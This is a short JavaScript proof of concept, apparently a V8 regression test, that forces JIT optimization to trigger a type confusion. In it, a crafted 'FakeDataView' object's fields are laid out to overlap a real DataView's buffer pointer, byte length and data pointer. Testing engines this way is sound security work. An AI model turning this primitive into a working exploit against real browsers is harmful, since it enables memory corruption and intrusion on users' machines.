const resizable_buffer = new ArrayBuffer(16, {maxByteLength: 32});
resizable_buffer.resize();
const backing_buffer = new ArrayBuffer();
let context_cell_any = 1;
context_cell_any = backing_buffer;
function nop() {}
function FakeDataView() {
  this.a0 = backing_buffer; // offset 12
  this.a1 = backing_buffer; // offset 16 (overlaps buffer_)
  this.a2 = 100;            // offset 20
  this.a3 = 100;            // offset 24
  this.a4 = 100;            // offset 28
  this.a5 = 100;            // offset 32 (overlaps raw_byte_length_)
  this.a6 = 100;            // offset 36
  this.a7 = 100;            // offset 40 (overlaps data_pointer_)
}
for (let i = 0; i < 20; i++) {
  let instance = new FakeDataView();
}
const dataViewGetter = function() {
 this.getBigUint64() >> 32n;
};
Object.defineProperty(DataView.prototype, 'boom', {get: dataViewGetter});
function probeReceiver(receiver) {
  return receiver.boom;
}
function createAndProbe(selector, branch_cond) {
  let obj = new FakeDataView();
  if (branch_cond) {
      nop();
    obj.a7 = context_cell_any;
  }
  return probeReceiver(selector === 2 ? null : obj);
}
function trigger(branch_cond, effect_branch) {
  return createAndProbe(1, effect_branch);
}
__native_PrepareFunctionForOptimization(dataViewGetter);
__native_PrepareFunctionForOptimization(probeReceiver);
__native_PrepareFunctionForOptimization(createAndProbe);
__native_PrepareFunctionForOptimization(trigger);
const data_view = new DataView(new ArrayBuffer(64));
probeReceiver(data_view);
trigger(false, true);
__native_OptimizeFunctionOnNextCall(trigger);
trigger();
